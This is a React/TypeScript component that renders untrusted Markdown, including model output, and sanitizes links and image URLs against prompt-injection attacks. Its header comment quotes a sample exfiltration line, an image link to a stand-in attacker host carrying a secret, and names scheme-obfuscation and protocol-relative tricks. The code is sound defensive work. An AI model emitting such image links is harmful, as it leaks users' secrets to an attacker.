import { createElement, type ComponentProps, type JSX } from "react";
import ReactMarkdown, { type Components, type UrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";

import { cn } from "@/lib/utils";

// The one renderer for untrusted Markdown: sources, summaries, answers, notes (the spec's
// Security section, Rendering). Their text comes from fetched pages, documents and model
// output, so a prompt injection writes it: nothing in it may run script or make the
// browser load something from elsewhere (`![x](https://attacker/?d=<secret>)`). No raw
// HTML (react-markdown without rehype-raw, and `skipHtml`), URLs through an allowlist;
// the Content Security Policy (src/lib/security-headers.ts) is the second line.
//
// No "use client": it has no state, so server and client components both render it.

const LINK_PROTOCOLS = new Set(["http:", "https:", "mailto:"]);

// Resolves relative URLs without knowing our origin (the server doesn't, the client may
// not agree): whatever resolves to another origin isn't relative.
const BASE = "https://same-origin.invalid";

/**
 * A link's href, or null when it may not be a link: absolute http(s) and mailto URLs, and
 * in-page fragments (GFM footnotes). Relative paths are refused too: a fetched page's
 * `/about` would point into this app.
 */
export function safeHref(url: string): string | null {
  const value = url.trim();
  if (/^#[^\s#]*$/.test(value)) return value;
  let parsed: URL;
  try {
    // Without a base: only absolute URLs parse. The parser drops tabs and newlines and
    // lowercases the scheme, so `JaVa\tscript:` is `javascript:` here.
    parsed = new URL(value);
  } catch {
    return null;
  }
  if (!LINK_PROTOCOLS.has(parsed.protocol)) return null;
  if (parsed.protocol !== "mailto:" && !parsed.hostname) return null;
  return parsed.href;
}

/**
 * An image's src, or null when it may not load: only paths on our own origin, returned
 * path-absolute. Never an absolute or protocol-relative URL (`//host`, `/\host`), never
 * `data:` (a place to smuggle content in, and the CSP allows data: images for the app's
 * own use).
 */
export function safeImageSrc(url: string): string | null {
  const value = url.trim();
  if (value === "") return null;
  let parsed: URL;
  try {
    parsed = new URL(value, BASE);
  } catch {
    return null;
  }
  if (parsed.origin !== BASE) return null;
  const path = `${parsed.pathname}${parsed.search}${parsed.hash}`;
  // `/.//host` resolves to the path `//host`, which a browser reads as another host.
  if (!path.startsWith("/") || path.startsWith("//")) return null;
  return path;
}

// react-markdown calls this for every URL attribute (href, src, cite, …). Anything not
// on an allowlist loses its attribute (null); the `a` and `img` components then render
// text.
const urlTransform: UrlTransform = (url, key, node) => {
  if (key === "href" && node.tagName === "a") return safeHref(url);
  if (key === "src" && node.tagName === "img") return safeImageSrc(url);
  return null;
};

// What Markdown and GFM produce (footnotes: section, sup; task lists: input). Anything
// else, e.g. from a plugin added later, is unwrapped to its content.
const ALLOWED_ELEMENTS = [
  "a",
  "blockquote",
  "br",
  "code",
  "del",
  "em",
  "h1",
  "h2",
  "h3",
  "h4",
  "h5",
  "h6",
  "hr",
  "img",
  "input",
  "li",
  "ol",
  "p",
  "pre",
  "section",
  "strong",
  "sup",
  "table",
  "tbody",
  "td",
  "th",
  "thead",
  "tr",
  "ul",
];

type Props<T extends keyof JSX.IntrinsicElements> = ComponentProps<T> & {
  // react-markdown's hast node: dropped, it isn't a DOM attribute.
  node?: unknown;
};

// An element with our classes added to its own (code blocks carry `language-…`).
function styled<T extends keyof JSX.IntrinsicElements>(tag: T, classes: string) {
  return function Styled({ node: _node, className, ...props }: Props<T>) {
    return createElement(tag, { ...props, className: cn(classes, className) });
  };
}

const components: Components = {
  a: ({ node: _node, href, children, ...props }: Props<"a">) => {
    // Refused by urlTransform: the text stays, the link goes.
    if (!href) return <span>{children}</span>;
    const external = !href.startsWith("#");
    return (
      <a
        {...props}
        href={href}
        className="font-medium text-primary underline underline-offset-4"
        {...(external && { target: "_blank", rel: "noopener noreferrer nofollow" })}
      >
        {children}
      </a>
    );
  },
  img: ({ src, alt, title }: Props<"img">) => {
    // Never an <img> for a refused URL: its alt text instead, so nothing is requested.
    if (typeof src !== "string" || src === "") {
      return alt ? <span className="text-muted-foreground italic">{alt}</span> : null;
    }
    return (
      // oxlint-disable-next-line nextjs/no-img-element -- our own files of unknown size, not layout images
      <img
        src={src}
        alt={alt ?? ""}
        title={title}
        className="my-4 max-w-full rounded-lg"
      />
    );
  },
  h1: styled("h1", "mt-6 mb-3 text-2xl font-semibold first:mt-0"),
  h2: styled("h2", "mt-6 mb-3 text-xl font-semibold first:mt-0"),
  h3: styled("h3", "mt-5 mb-2 text-lg font-semibold first:mt-0"),
  h4: styled("h4", "mt-4 mb-2 font-semibold first:mt-0"),
  h5: styled("h5", "mt-4 mb-2 font-semibold first:mt-0"),
  h6: styled("h6", "mt-4 mb-2 font-semibold text-muted-foreground first:mt-0"),
  p: styled("p", "my-3 leading-7 first:mt-0 last:mb-0"),
  ul: styled("ul", "my-3 list-disc pl-6 [&_ol]:my-1 [&_ul]:my-1"),
  ol: styled("ol", "my-3 list-decimal pl-6 [&_ol]:my-1 [&_ul]:my-1"),
  li: styled("li", "my-1 leading-7"),
  blockquote: styled("blockquote", "my-4 border-l-2 pl-4 text-muted-foreground italic"),
  hr: styled("hr", "my-6"),
  pre: styled(
    "pre",
    "my-4 overflow-x-auto rounded-lg bg-muted p-4 font-mono text-sm [&_code]:bg-transparent [&_code]:p-0",
  ),
  code: styled("code", "rounded bg-muted px-1 py-0.5 font-mono text-[0.9em]"),
  table: ({ node: _node, className, ...props }: Props<"table">) => (
    <div className="my-4 overflow-x-auto">
      <table className={cn("w-full border-collapse text-sm", className)} {...props} />
    </div>
  ),
  th: styled("th", "border px-3 py-2 text-left font-semibold"),
  td: styled("td", "border px-3 py-2"),
};

export function Markdown({
  children,
  className,
}: {
  children: string;
  className?: string;
}) {
  return (
    <div className={cn("text-sm break-words", className)}>
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        skipHtml
        allowedElements={ALLOWED_ELEMENTS}
        unwrapDisallowed
        urlTransform={urlTransform}
        components={components}
      >
        {children}
      </ReactMarkdown>
    </div>
  );
}
